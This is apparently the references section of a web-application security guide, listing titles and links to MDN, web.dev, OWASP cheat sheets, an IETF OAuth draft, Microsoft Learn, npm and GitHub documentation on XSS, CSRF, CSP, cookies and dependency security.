- MDN, Set-Cookie and SameSite: https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie
- web.dev, "Mitigate cross-site scripting (XSS) with a strict Content Security Policy": https://web.dev/articles/strict-csp
- web.dev, "Prevent DOM-based cross-site scripting vulnerabilities with Trusted Types": https://web.dev/articles/trusted-types
- OWASP Cross Site Scripting Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- OWASP Cross-Site Request Forgery Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html
- OWASP Content Security Policy Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html
- OWASP Unvalidated Redirects and Forwards Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html
- OWASP NPM Security Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/NPM_Security_Cheat_Sheet.html
- OWASP Top 10: https://owasp.org/Top10/
- IETF, "OAuth 2.0 for Browser-Based Applications": https://datatracker.ietf.org/doc/draft-ietf-oauth-browser-based-apps/
- Microsoft Learn, Microsoft identity platform and MSAL: https://learn.microsoft.com/en-us/entra/identity-platform/
- Microsoft Learn, Static Web Apps configuration: https://learn.microsoft.com/en-us/azure/static-web-apps/configuration
- npm docs, "Generating provenance statements" and `npm audit`: https://docs.npmjs.com/generating-provenance-statements
- GitHub docs, Dependabot: https://docs.github.com/en/code-security/dependabot
